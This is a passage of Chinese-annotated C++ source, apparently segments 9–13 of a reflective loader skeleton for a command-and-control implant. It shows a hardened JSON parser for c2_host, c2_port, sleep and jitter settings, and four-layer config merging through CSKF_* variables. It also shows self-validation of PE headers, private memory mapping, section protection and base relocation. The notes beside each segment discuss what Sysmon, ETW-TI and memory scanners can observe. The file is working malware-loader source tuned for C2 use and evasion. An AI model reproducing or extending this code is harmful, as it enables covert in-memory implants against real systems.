    return TRUE;
}

// JSON_CURSOR：记录当前扫描指针与结束指针；所有解析函数都显式检查 p 与 end。
struct JSON_CURSOR {
    const CHAR* p;
    const CHAR* end;
};

// JsonSkipWs：跳过 JSON 允许的四种空白字符（空格、制表、回车、换行）。
static void JsonSkipWs(JSON_CURSOR* c) {
    while (c->p < c->end) {
        CHAR ch = *c->p;
        if (ch == ' ' || ch == '\t' || ch == '\r' || ch == '\n') ++c->p;
        else break;
    }
}

// JsonHexVal：把单个十六进制字符转为 0–15，非法返回 -1。
static int JsonHexVal(CHAR c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

// JsonPutChar：把字符写入输出缓冲；超容量时置 *truncated 并继续消费输入以保持语法解析完整。
static void JsonPutChar(CHAR* out, DWORD cap, DWORD* used, CHAR ch, BOOL* truncated) {
    if (*used + 1 < cap) out[(*used)++] = ch;
    else *truncated = TRUE;
}

// JsonParseString：解析 JSON 字符串（含转义与 \uXXXX）；返回 FALSE 表示语法非法或代理项；
// outTruncated 返回 TRUE 表示输出缓冲不足（输入仍被完整消费）；输出始终 NUL 结尾。
static BOOL JsonParseString(JSON_CURSOR* c, CHAR* out, DWORD cap, BOOL* outTruncated) {
    *outTruncated = FALSE;
    if (cap == 0) return FALSE;
    out[0] = '\0';
    if (c->p >= c->end || *c->p != '"') return FALSE;
    ++c->p;                                              // 跳过起始引号
    DWORD used = 0;
    while (c->p < c->end) {
        BYTE ch = (BYTE)*c->p++;
        if (ch == '"') { out[used] = '\0'; return TRUE; } // 字符串结束
        if (ch < 0x20) return FALSE;                     // 未转义控制字符非法
        if (ch != '\\') { JsonPutChar(out, cap, &used, (CHAR)ch, outTruncated); continue; }
        if (c->p >= c->end) return FALSE;                // 反斜杠后缺字符
        CHAR esc = *c->p++;
        if (esc == '"' || esc == '\\' || esc == '/') JsonPutChar(out, cap, &used, esc, outTruncated);
        else if (esc == 'b') JsonPutChar(out, cap, &used, '\b', outTruncated);
        else if (esc == 'f') JsonPutChar(out, cap, &used, '\f', outTruncated);
        else if (esc == 'n') JsonPutChar(out, cap, &used, '\n', outTruncated);
        else if (esc == 'r') JsonPutChar(out, cap, &used, '\r', outTruncated);
        else if (esc == 't') JsonPutChar(out, cap, &used, '\t', outTruncated);
        else if (esc == 'u') {                           // \uXXXX：支持 BMP 非代理码点
            if (c->end - c->p < 4) return FALSE;
            DWORD cp = 0;
            for (int k = 0; k < 4; ++k) {
                int hv = JsonHexVal(c->p[k]);
                if (hv < 0) return FALSE;
                cp = (cp << 4) | (DWORD)hv;
            }
            c->p += 4;
            if (cp >= 0xD800 && cp <= 0xDFFF) return FALSE;  // 代理项需成对处理，本解析器拒绝
            if (cp <= 0x7F) JsonPutChar(out, cap, &used, (CHAR)cp, outTruncated);
            else if (cp <= 0x7FF) {                      // 2 字节 UTF-8
                JsonPutChar(out, cap, &used, (CHAR)(0xC0 | (cp >> 6)), outTruncated);
                JsonPutChar(out, cap, &used, (CHAR)(0x80 | (cp & 0x3F)), outTruncated);
            } else {                                     // 3 字节 UTF-8
                JsonPutChar(out, cap, &used, (CHAR)(0xE0 | (cp >> 12)), outTruncated);
                JsonPutChar(out, cap, &used, (CHAR)(0x80 | ((cp >> 6) & 0x3F)), outTruncated);
                JsonPutChar(out, cap, &used, (CHAR)(0x80 | (cp & 0x3F)), outTruncated);
            }
        } else {
            return FALSE;                                // 未知转义序列
        }
    }
    return FALSE;                                        // 到达末尾仍未闭合
}

// JsonParseU32：解析无符号十进制整数（无前导零、无小数/指数/负号）；失败返回 FALSE。
static BOOL JsonParseU32(JSON_CURSOR* c, DWORD* out) {
    if (c->p >= c->end || *c->p < '0' || *c->p > '9') return FALSE;
    if (*c->p == '0') {                                  // JSON 不允许 0 后紧跟数字
        ++c->p;
        if (c->p < c->end && *c->p >= '0' && *c->p <= '9') return FALSE;
        *out = 0;
        return TRUE;
    }
    ULONGLONG v = 0;
    while (c->p < c->end && *c->p >= '0' && *c->p <= '9') {
        v = v * 10 + (DWORD)(*c->p - '0');
        if (v > 0xFFFFFFFFull) return FALSE;             // 超出 uint32
        ++c->p;
    }
    if (c->p < c->end && (*c->p == '.' || *c->p == 'e' || *c->p == 'E')) return FALSE;
    *out = (DWORD)v;
    return TRUE;
}

// JsonSkipString：语法校验并跳过任意 JSON 字符串（含转义）；不写输出缓冲。
static BOOL JsonSkipString(JSON_CURSOR* c) {
    if (c->p >= c->end || *c->p != '"') return FALSE;
    ++c->p;
    while (c->p < c->end) {
        BYTE ch = (BYTE)*c->p++;
        if (ch == '"') return TRUE;
        if (ch < 0x20) return FALSE;
        if (ch != '\\') continue;
        if (c->p >= c->end) return FALSE;
        CHAR esc = *c->p++;
        if (esc == 'u') {
            if (c->end - c->p < 4) return FALSE;
            for (int k = 0; k < 4; ++k) if (JsonHexVal(c->p[k]) < 0) return FALSE;
            c->p += 4;
        } else if (!(esc == '"' || esc == '\\' || esc == '/' || esc == 'b' ||
                     esc == 'f' || esc == 'n' || esc == 'r' || esc == 't')) {
            return FALSE;
        }
    }
    return FALSE;
}

// JsonSkipValue：跳过未知字段的字符串/无符号整数/true/false/null；不支持嵌套对象与数组。
static BOOL JsonSkipValue(JSON_CURSOR* c) {
    if (c->p >= c->end) return FALSE;
    if (*c->p == '"') return JsonSkipString(c);
    if (*c->p >= '0' && *c->p <= '9') {
        DWORD dummy = 0;
        return JsonParseU32(c, &dummy);
    }
    const CHAR* tokens[3] = { "true", "false", "null" };
    for (int t = 0; t < 3; ++t) {
        SIZE_T n = StrLenA(tokens[t]);
        if ((SIZE_T)(c->end - c->p) >= n) {
            BOOL same = TRUE;
            for (SIZE_T i = 0; i < n; ++i) if (c->p[i] != tokens[t][i]) same = FALSE;
            if (same) { c->p += n; return TRUE; }
        }
    }
    return FALSE;                                        // 嵌套对象/数组或其他 token 拒绝
}
```
条件：见卡头前提；本段只处理调用方提供且已校验 UTF-8 的配置缓冲；JSON 数值仅接受 32 位无符号整数，未知字段只支持标量值。
检测/噪声：无独立行为，随配置合并（`ResolveConfig`）触发；不访问文件与网络，不产生遥测事件。

### 9. 扁平 JSON 对象解析到配置结构

本段把配置 JSON 解析为 `UDRL_CONFIG` 的字段覆盖：顶层必须是对象，已知键 `c2_host`、`c2_port`、`sleep_ms`、`jitter` 各只能出现一次，类型不符返回 `E_VERIFY`，重复键/语法错误/尾随内容/BOM/非 UTF-8/超过缓冲返回 `E_JSON`，主机超过 63 字符或端口越界返回 `E_ARG`；未知键的值只接受字符串、无符号整数、`true`、`false`、`null` 并跳过，嵌套对象/数组判为不支持的 JSON 结构。`outSeen` 返回已出现的字段位掩码，便于调用方核对覆盖范围。

```cpp
// udrl_skeleton.cpp 第 9/16 段：扁平 JSON 对象解析到配置结构
// 字段出现位掩码：用于检测重复键，并记录 JSON 层实际覆盖了哪些字段。
constexpr DWORD kSeenHost = 1u;
constexpr DWORD kSeenPort = 2u;
constexpr DWORD kSeenSleep = 4u;
constexpr DWORD kSeenJitter = 8u;

// ParseConfigJson：解析扁平配置 JSON 并只覆盖出现的字段；返回 FALSE 时已写入 g_state 结果码。
// 输入 buf/len 为文件内容（UTF-8 无 BOM），cfg 为已从只读全局常量复制的配置副本。
static BOOL ParseConfigJson(const CHAR* buf, DWORD len, UDRL_CONFIG* cfg, DWORD* outSeen) {
    if (!buf || !cfg || !outSeen || len == 0) {
        SetStatus(3, "E_JSON", "empty or invalid JSON buffer");
        return FALSE;
    }
    if (len >= 3 && (BYTE)buf[0] == 0xEF && (BYTE)buf[1] == 0xBB && (BYTE)buf[2] == 0xBF) {
        SetStatus(3, "E_JSON", "UTF-8 BOM is not allowed");
        return FALSE;
    }
    if (!IsValidUtf8((const BYTE*)buf, len)) {
        SetStatus(3, "E_JSON", "config JSON is not valid UTF-8");
        return FALSE;
    }
    JSON_CURSOR c;
    c.p = buf;
    c.end = buf + len;
    JsonSkipWs(&c);
    if (c.p >= c.end || *c.p != '{') {
        SetStatus(3, "E_JSON", "config JSON top-level must be an object");
        return FALSE;
    }
    ++c.p;                                              // 跳过顶层 '{'
    DWORD seen = 0;
    JsonSkipWs(&c);
    if (c.p < c.end && *c.p == '}') {
        ++c.p;                                          // 允许空对象，表示不覆盖任何字段
    } else {
        for (;;) {
            JsonSkipWs(&c);
            CHAR key[64];
            BOOL keyTrunc = FALSE;
            if (!JsonParseString(&c, key, (DWORD)sizeof(key), &keyTrunc) || keyTrunc) {
                SetStatus(3, "E_JSON", "invalid or overlong JSON key");
                return FALSE;
            }
            JsonSkipWs(&c);
            if (c.p >= c.end || *c.p != ':') {
                SetStatus(3, "E_JSON", "expected ':' after JSON key");
                return FALSE;
            }
            ++c.p;                                      // 跳过 ':'
            JsonSkipWs(&c);
            if (c.p >= c.end) {
                SetStatus(3, "E_JSON", "unexpected end of JSON");
                return FALSE;
            }
            if (StrEqA(key, "c2_host")) {               // 字符串字段：限制 63 字符以内
                if (seen & kSeenHost) { SetStatus(3, "E_JSON", "duplicate c2_host"); return FALSE; }
                if (*c.p != '"') { SetStatus(3, "E_VERIFY", "c2_host must be a string"); return FALSE; }
                BOOL trunc = FALSE;
                if (!JsonParseString(&c, cfg->host, kHostBuf, &trunc)) {
                    SetStatus(3, "E_JSON", "invalid c2_host string");
                    return FALSE;
                }
                if (trunc) { SetStatus(1, "E_ARG", "c2_host exceeds 63 chars"); return FALSE; }
                seen |= kSeenHost;
            } else if (StrEqA(key, "c2_port")) {        // 端口字段：1–65535 无符号整数
                if (seen & kSeenPort) { SetStatus(3, "E_JSON", "duplicate c2_port"); return FALSE; }
                if (*c.p < '0' || *c.p > '9') { SetStatus(3, "E_VERIFY", "c2_port must be a number"); return FALSE; }
                DWORD v = 0;
                if (!JsonParseU32(&c, &v)) { SetStatus(3, "E_JSON", "c2_port is not uint32"); return FALSE; }
                if (v == 0 || v > 65535) { SetStatus(1, "E_ARG", "c2_port out of range"); return FALSE; }
                cfg->port = (WORD)v;
                seen |= kSeenPort;
            } else if (StrEqA(key, "sleep_ms")) {       // 休眠字段：范围由最终校验判定
                if (seen & kSeenSleep) { SetStatus(3, "E_JSON", "duplicate sleep_ms"); return FALSE; }
                if (*c.p < '0' || *c.p > '9') { SetStatus(3, "E_VERIFY", "sleep_ms must be a number"); return FALSE; }
                DWORD v = 0;
                if (!JsonParseU32(&c, &v)) { SetStatus(3, "E_JSON", "sleep_ms is not uint32"); return FALSE; }
                cfg->sleep_ms = v;
                seen |= kSeenSleep;
            } else if (StrEqA(key, "jitter")) {         // 抖动字段：范围由最终校验判定
                if (seen & kSeenJitter) { SetStatus(3, "E_JSON", "duplicate jitter"); return FALSE; }
                if (*c.p < '0' || *c.p > '9') { SetStatus(3, "E_VERIFY", "jitter must be a number"); return FALSE; }
                DWORD v = 0;
                if (!JsonParseU32(&c, &v)) { SetStatus(3, "E_JSON", "jitter is not uint32"); return FALSE; }
                cfg->jitter = v;
                seen |= kSeenJitter;
            } else {
                if (!JsonSkipValue(&c)) {               // 未知字段仅跳过标量值
                    SetStatus(3, "E_JSON", "unknown field must have scalar value");
                    return FALSE;
                }
            }
            JsonSkipWs(&c);
            if (c.p >= c.end) {
                SetStatus(3, "E_JSON", "unterminated JSON object");
                return FALSE;
            }
            if (*c.p == ',') { ++c.p; continue; }        // 下一个键值对
            if (*c.p == '}') { ++c.p; break; }           // 对象结束
            SetStatus(3, "E_JSON", "expected ',' or '}' in JSON object");
            return FALSE;
        }
    }
    JsonSkipWs(&c);
    if (c.p != c.end) {
        SetStatus(3, "E_JSON", "trailing content after JSON object");
        return FALSE;
    }
    *outSeen = seen;
    return TRUE;
}
```
条件：见卡头前提；配置文件必须 ≤1 MiB、UTF-8 无 BOM、顶层单层对象；字段名固定为 `c2_host`、`c2_port`、`sleep_ms`、`jitter`，未知字段只接受标量值。
检测/噪声：无独立行为，随 `ResolveConfig` 读取配置后触发；解析在内存缓冲中进行，不产生文件或网络事件。

### 10. 四层配置合并 `ResolveConfig`

本段按 D02 合并顺序组装最终配置：先从只读全局常量 `g_udrlConfig` 复制最低层，再读取 `CSKF_CONFIG`（未设置时尝试默认 `./cskf.json`，不存在跳过）并解析 JSON 覆盖已出现字段，随后应用 `CSKF_*` 环境变量，最后在 `lpParameter` 非空时校验其 `magic` 并用该结构整体覆盖；每一步后最终统一执行 `ValidateConfig`。成功时输出 `config.loaded` 摘要并清空状态；失败时保留 `SetStatus` 写入的结果码、短码与说明。

```cpp
// udrl_skeleton.cpp 第 10/16 段：四层配置合并 ResolveConfig
// ResolveConfig：按 覆盖结构 > 环境变量 > JSON 文件 > 只读全局常量 的优先级合并配置。
// 输入 overrideCfg 可为 NULL（无 loader 覆盖）；out 为调用方提供的 UDRL_CONFIG 缓冲；
// 返回 TRUE 时 *out 为已校验配置且已写 config.loaded，返回 FALSE 时 g_state 保存结果码。
static BOOL ResolveConfig(const UDRL_CONFIG* overrideCfg, UDRL_CONFIG* out) {
    if (!out) { SetStatus(3, "E_VERIFY", "null output config"); return FALSE; }
    // 第 4 层（最低）：只读全局常量 g_udrlConfig，先校验其自身合法
    CopyBytes(out, &g_udrlConfig, sizeof(UDRL_CONFIG));
    if (!ValidateConfig(out)) return FALSE;
    // 第 3 层：JSON 配置文件；路径优先 CSKF_CONFIG，否则默认 ./cskf.json
    CHAR configPath[260];
    DWORD pathLen = g_api.GetEnvironmentVariableA("CSKF_CONFIG", configPath, (DWORD)sizeof(configPath));
    BOOL explicitPath = FALSE;
    if (pathLen >= sizeof(configPath)) {
        SetStatus(1, "E_ARG", "CSKF_CONFIG path too long");
        return FALSE;
    }
    if (pathLen > 0) {
        explicitPath = TRUE;                            // 显式路径不存在时按 E_ARG 报错
    } else if (!StrCpyBounded(configPath, sizeof(configPath), "./cskf.json")) {
        SetStatus(1, "E_ARG", "default config path init failed");
        return FALSE;
    }
    CHAR* jsonBuf = (CHAR*)g_api.VirtualAlloc(NULL, kMaxConfigBytes, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!jsonBuf) {
        SetStatus(2, "E_INTERNAL", "config buffer allocation failed");
        return FALSE;
    }
    DWORD jsonLen = 0;
    BOOL notFound = FALSE;
    BOOL haveJson = ReadConfigFile(configPath, jsonBuf, kMaxConfigBytes, &jsonLen, &notFound);
    if (haveJson) {                                     // 解析成功后在内存中覆盖字段
        DWORD seen = 0;
        BOOL ok = ParseConfigJson(jsonBuf, jsonLen, out, &seen);
        g_api.VirtualFree(jsonBuf, 0, MEM_RELEASE);
        if (!ok) return FALSE;
    } else {
        g_api.VirtualFree(jsonBuf, 0, MEM_RELEASE);
        if (!notFound) return FALSE;                    // 打开/读取/权限错误已写入状态
        if (explicitPath) {                             // 显式路径缺失按 E_ARG 失败
            SetStatus(1, "E_ARG", "CSKF_CONFIG file not found");
            return FALSE;
        }
    }
    // 第 2 层：环境变量 CSKF_C2_HOST/CSKF_C2_PORT/CSKF_SLEEP_MS/CSKF_JITTER
    if (!ApplyEnvOverrides(out)) return FALSE;
    // 第 1 层（最高）：loader 经 lpParameter 传入的覆盖结构，整块替换
    if (overrideCfg) {
        if (overrideCfg->magic != kUdrlMagic) {
            SetStatus(3, "E_VERIFY", "override config magic mismatch");
            return FALSE;
        }
        CopyBytes(out, overrideCfg, sizeof(UDRL_CONFIG));
    }
    // 最终校验：所有层合并后统一检查范围与格式
    if (!ValidateConfig(out)) return FALSE;
    CHAR summary[256];
    FormatConfigSummary(summary, (DWORD)sizeof(summary), out);
    WriteJsonLine(0, "config.loaded", summary, NULL, 0, FALSE);
    ClearStatus();
    return TRUE;
}
```
条件：见卡头前提；本段另需 `ResolveAllApis()` 已就绪且配置缓冲分配成功；`lpParameter` 非空时调用方须保证指向可读的 `UDRL_CONFIG`；`CSKF_CONFIG` 显式路径不存在会返回失败，默认路径不存在则跳过。
检测/噪声：读取 JSON 与环境变量不产生目标侧网络事件；`config.loaded` 只记录四项摘要，不输出原始配置文本与地址；环境变量与配置文件均由测试方在隔离机临时设置/删除。

### 11. 源映像头校验

本段在取 `__ImageBase` 后校验源映像的 `IMAGE_DOS_HEADER` 与 `IMAGE_NT_HEADERS64`：签名、`e_lfanew`、x64 机器类型、PE32+ 魔数、节数、`SizeOfImage`/`SizeOfHeaders`/`SectionAlignment` 关系、节表边界、各节范围与对齐、`.reloc`/导入目录范围以及入口点 RVA。全部通过后才允许分配新映像；任何失败都写 `E_VERIFY` 并在调用方记录 `loader.fail`。

```cpp
// udrl_skeleton.cpp 第 11/16 段：源映像头校验
// ValidateSourceImage：校验源映像 PE 头、节表与关键目录，输出 NT 头指针与 SizeOfImage。
// 输入 srcBase 为 __ImageBase 地址（按映像布局暂存）；返回 FALSE 时 g_state 保存失败原因。
static BOOL ValidateSourceImage(BYTE* srcBase, IMAGE_NT_HEADERS64** outNt, DWORD* outImageSize) {
    if (!srcBase || !outNt || !outImageSize) {
        SetStatus(3, "E_VERIFY", "invalid source image arguments");
        return FALSE;
    }
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)srcBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        SetStatus(3, "E_VERIFY", "source image missing MZ signature");
        return FALSE;
    }
    if (dos->e_lfanew < (LONG)sizeof(IMAGE_DOS_HEADER) || dos->e_lfanew > 0x100000) {
        SetStatus(3, "E_VERIFY", "e_lfanew out of sane range");
        return FALSE;
    }
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(srcBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        SetStatus(3, "E_VERIFY", "source image missing PE signature");
        return FALSE;
    }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        SetStatus(3, "E_VERIFY", "source image is not x64");
        return FALSE;
    }
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        SetStatus(3, "E_VERIFY", "source image is not PE32+");
        return FALSE;
    }
    WORD sectionCount = nt->FileHeader.NumberOfSections;
    if (sectionCount == 0 || sectionCount > kMaxSections) {
        SetStatus(3, "E_VERIFY", "section count out of range");
        return FALSE;
    }
    DWORD sizeOfImage = nt->OptionalHeader.SizeOfImage;
    DWORD sizeOfHeaders = nt->OptionalHeader.SizeOfHeaders;
    DWORD align = nt->OptionalHeader.SectionAlignment;
    if (align < 0x1000 || (align & (align - 1)) != 0) {
        SetStatus(3, "E_VERIFY", "invalid section alignment");
        return FALSE;
    }
    if (sizeOfImage == 0 || sizeOfImage > kMaxImageSize || (sizeOfImage % align) != 0) {
        SetStatus(3, "E_VERIFY", "SizeOfImage invalid or unaligned");
        return FALSE;
    }
    if (sizeOfHeaders == 0 || sizeOfHeaders > sizeOfImage) {
        SetStatus(3, "E_VERIFY", "SizeOfHeaders invalid");
        return FALSE;
    }
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    ULONG_PTR tableEnd = (ULONG_PTR)(sec + sectionCount) - (ULONG_PTR)srcBase;
    if (tableEnd > sizeOfHeaders || tableEnd > sizeOfImage) {
        SetStatus(3, "E_VERIFY", "section table extends past headers");
        return FALSE;
    }
    for (WORD i = 0; i < sectionCount; ++i) {           // 逐节校验 RVA 对齐与范围
        DWORD va = sec[i].VirtualAddress;
        DWORD vs = sec[i].Misc.VirtualSize;
        DWORD rs = sec[i].SizeOfRawData;
        ULONGLONG span = vs > rs ? (ULONGLONG)vs : (ULONGLONG)rs;
        if (va == 0 || (va % align) != 0) {
            SetStatus(3, "E_VERIFY", "section RVA invalid or unaligned");
            return FALSE;
        }
        if ((ULONGLONG)va + span > (ULONGLONG)sizeOfImage) {
            SetStatus(3, "E_VERIFY", "section extends past SizeOfImage");
            return FALSE;
        }
    }
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_BASERELOC) {
        SetStatus(3, "E_VERIFY", "too few data directories");
        return FALSE;
    }
    IMAGE_DATA_DIRECTORY reloc = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!reloc.VirtualAddress || reloc.Size < sizeof(IMAGE_BASE_RELOCATION) ||
        reloc.VirtualAddress > sizeOfImage || reloc.Size > sizeOfImage - reloc.VirtualAddress) {
        SetStatus(3, "E_VERIFY", "missing or invalid .reloc directory");
        return FALSE;
    }
    IMAGE_DATA_DIRECTORY imp = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!imp.VirtualAddress || imp.Size < sizeof(IMAGE_IMPORT_DESCRIPTOR) ||
        imp.VirtualAddress > sizeOfImage || imp.Size > sizeOfImage - imp.VirtualAddress) {
        SetStatus(3, "E_VERIFY", "missing or invalid import directory");
        return FALSE;
    }
    DWORD entry = nt->OptionalHeader.AddressOfEntryPoint;
    if (entry == 0 || entry >= sizeOfImage) {
        SetStatus(3, "E_VERIFY", "AddressOfEntryPoint invalid");
        return FALSE;
    }
    *outNt = nt;
    *outImageSize = sizeOfImage;
    WriteJsonLine(0, "image.header", "source PE header validated", NULL, sizeOfImage, TRUE);
    return TRUE;
}
```
条件：见卡头前提；源映像须按映像布局暂存且 x64、PE32+、含 `.reloc` 与导入目录；只校验头与目录范围，不校验磁盘文件与签名。
检测/噪声：无独立行为，随 `ReflectiveLoad` 触发；校验读取自身内存，不产生文件、网络或注册表事件；成功时写 `image.header` 日志。

### 12. 映像分配、节复制与节保护

本段用 `VirtualAlloc(MEM_RESERVE|MEM_COMMIT, PAGE_READWRITE)` 分配 `SizeOfImage` 的新映像，清零后复制头部与各节有效数据（按源/目标相同的 `VirtualAddress` 布局，复制 `min(VirtualSize, SizeOfRawData)` 字节），再按 PE 节 `Characteristics` 映射页保护并设置头页只读。分配被拒（如 ACG/CFG 限制）返回 `E_PERM`，其他分配失败返回 `E_INTERNAL`；页保护失败按错误码区分 `E_PERM` 与 `E_VERIFY`。

```cpp
// udrl_skeleton.cpp 第 12/16 段：映像分配、节复制与节保护
// MapImage：申请新映像并按节表复制头部与节数据；成功时 *outBase 指向新基址。
// 源与目标都按映像布局（头与节使用 VirtualAddress 偏移），不读取 PointerToRawData。
static BOOL MapImage(BYTE* srcBase, IMAGE_NT_HEADERS64* nt, BYTE** outBase) {
    DWORD imageSize = nt->OptionalHeader.SizeOfImage;
    DWORD headersSize = nt->OptionalHeader.SizeOfHeaders;
    BYTE* dst = (BYTE*)g_api.VirtualAlloc(NULL, imageSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!dst) {
        DWORD e = g_api.GetLastError();
        if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "VirtualAlloc denied by process policy");
        else SetStatus(2, "E_INTERNAL", "VirtualAlloc failed for image");
        return FALSE;
    }
    ZeroBytes(dst, imageSize);                          // VirtualAlloc 已清零，显式保持可读性
    CopyBytes(dst, srcBase, headersSize);               // 复制 DOS/NT/节表头
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    WORD sectionCount = nt->FileHeader.NumberOfSections;
    for (WORD i = 0; i < sectionCount; ++i) {
        DWORD va = sec[i].VirtualAddress;
        DWORD vs = sec[i].Misc.VirtualSize;
        DWORD rs = sec[i].SizeOfRawData;
        DWORD copyLen = vs;
        if (rs < copyLen) copyLen = rs;                 // 只复制源镜像中有文件数据的部分
        if (copyLen == 0) continue;                     // .bss 等无原始数据，保持零填充
        CopyBytes(dst + va, srcBase + va, copyLen);     // 按同一 RVA 复制节内容
    }
    *outBase = dst;
    WriteJsonLine(0, "image.mapped", "image mapped and sections copied", NULL, imageSize, TRUE);
    return TRUE;
}

// ProtectionFor：把 PE 节 Characteristics 映射为 Win32 页保护常量。
static DWORD ProtectionFor(DWORD characteristics) {
    BOOL x = (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
    BOOL r = (characteristics & IMAGE_SCN_MEM_READ) != 0;
    BOOL w = (characteristics & IMAGE_SCN_MEM_WRITE) != 0;
    if (x) return w ? PAGE_EXECUTE_READWRITE : (r ? PAGE_EXECUTE_READ : PAGE_EXECUTE);
    if (w) return PAGE_READWRITE;
    return r ? PAGE_READONLY : PAGE_NOACCESS;
}

// ApplySectionProtections：先设头页只读，再逐节设置页保护；任一失败返回 FALSE 并写状态。
static BOOL ApplySectionProtections(BYTE* base, IMAGE_NT_HEADERS64* nt) {
    DWORD oldProt = 0;
    if (!g_api.VirtualProtect(base, nt->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &oldProt)) {
        DWORD e = g_api.GetLastError();
        if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "headers VirtualProtect denied");
        else SetStatus(3, "E_VERIFY", "headers VirtualProtect failed");
        return FALSE;
    }
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    WORD sectionCount = nt->FileHeader.NumberOfSections;
    for (WORD i = 0; i < sectionCount; ++i) {
        DWORD vs = sec[i].Misc.VirtualSize;
        if (vs == 0) continue;                          // 空节无需改保护
        DWORD prot = ProtectionFor(sec[i].Characteristics);
        if (!g_api.VirtualProtect(base + sec[i].VirtualAddress, vs, prot, &oldProt)) {
            DWORD e = g_api.GetLastError();
            if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "section VirtualProtect denied");
            else SetStatus(3, "E_VERIFY", "section VirtualProtect failed");
            return FALSE;
        }
    }
    WriteJsonLine(0, "image.protected", "section protections applied", NULL, nt->OptionalHeader.SizeOfImage, TRUE);
    return TRUE;
}
```
条件：见卡头前提；新映像地址由 `VirtualAlloc` 决定，通常不同于源 `__ImageBase`，后续必须完成重定位；进程启用 ACG 等缓解时 `VirtualProtect` 可能被拒，按 `E_PERM` 分支清理。
检测/噪声：产生私有可执行内存分配与页保护切换（`MEM_PRIVATE`，最终出现 `PAGE_EXECUTE_READ`/`PAGE_READWRITE` 等），Sysmon 无通用内存事件；ETW-TI 的 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`（需相应消费权限）可观测，内存扫描可见私有映像中的 MZ/PE 头与节内容。

### 13. `.reloc` 基址重定位

本段遍历 `.reloc` 目录的 `IMAGE_BASE_RELOCATION` 块，按 `newBase - oldBase` 的差值为每个 `IMAGE_REL_BASED_DIR64` 槽加上重定位量；`IMAGE_REL_BASED_ABSOLUTE`（对齐填充）跳过，其他重定位类型、块边界越界、槽越过 `SizeOfImage` 或未按 8 字节对齐均按 `E_VERIFY` 失败。无法找到有效 `.reloc` 或目录范围非法时同样拒绝，避免把按旧基址编码的绝对地址用于新映像。

```cpp
// udrl_skeleton.cpp 第 13/16 段：.reloc 基址重定位
// ApplyRelocations：在新映像上应用 DIR64 重定位；newBase/oldBase 分别为新分配基址与源 __ImageBase。
// 返回 FALSE 时 g_state 保存 E_VERIFY 原因，调用方负责 VirtualFree(newBase)。
static BOOL ApplyRelocations(BYTE* newBase, BYTE* oldBase, IMAGE_NT_HEADERS64* nt) {
    DWORD sizeOfImage = nt->OptionalHeader.SizeOfImage;
    IMAGE_DATA_DIRECTORY dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dd.VirtualAddress || dd.Size < sizeof(IMAGE_BASE_RELOCATION) ||
        dd.VirtualAddress > sizeOfImage || dd.Size > sizeOfImage - dd.VirtualAddress) {
        SetStatus(3, "E_VERIFY", ".reloc directory invalid");
        return FALSE;
    }
    ULONG_PTR delta = (ULONG_PTR)newBase - (ULONG_PTR)oldBase;  // 新基址相对源基址的差值
    DWORD offset = 0;
    while (offset < dd.Size) {
        if (offset + sizeof(IMAGE_BASE_RELOCATION) > dd.Size) {
            SetStatus(3, "E_VERIFY", "relocation block header truncated");
            return FALSE;
        }
        BYTE* blockPtr = newBase + dd.VirtualAddress + offset;
        IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)blockPtr;
        DWORD blockSize = block->SizeOfBlock;
        if (blockSize < sizeof(IMAGE_BASE_RELOCATION) || blockSize > dd.Size - offset) {
            SetStatus(3, "E_VERIFY", "relocation block size invalid");
            return FALSE;
        }
        DWORD entryCount = (blockSize - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        WORD* entries = (WORD*)(blockPtr + sizeof(IMAGE_BASE_RELOCATION));
        for (DWORD i = 0; i < entryCount; ++i) {
            WORD entry = entries[i];
            WORD type = (WORD)(entry >> 12);            // 高 4 位为基址重定位类型
            WORD ofs = (WORD)(entry & 0x0FFF);          // 低 12 位为页内偏移
            if (type == IMAGE_REL_BASED_ABSOLUTE) continue;  // 0：仅用于块对齐的填充项
            if (type != IMAGE_REL_BASED_DIR64) {        // x64 仅接受 64 位指针重定位
                SetStatus(3, "E_VERIFY", "unsupported relocation type");
                return FALSE;
            }
            ULONGLONG targetRva = (ULONGLONG)block->VirtualAddress + ofs;
            if (targetRva + sizeof(ULONGLONG) > (ULONGLONG)sizeOfImage) {
                SetStatus(3, "E_VERIFY", "relocation target out of image");
                return FALSE;
            }
            if ((targetRva & 7) != 0) {                 // DIR64 槽必须 8 字节对齐
                SetStatus(3, "E_VERIFY", "relocation target unaligned");
                return FALSE;
            }
            ULONGLONG* slot = (ULONGLONG*)(newBase + (SIZE_T)targetRva);
            *slot = (ULONGLONG)((ULONG_PTR)(*slot) + delta);  // 旧绝对地址加差值得到新地址
        }
        offset += blockSize;                            // 前进到下一重定位块
    }
    WriteJsonLine(0, "reloc.applied", "base relocations applied", NULL, 0, FALSE);
    return TRUE;
}
```
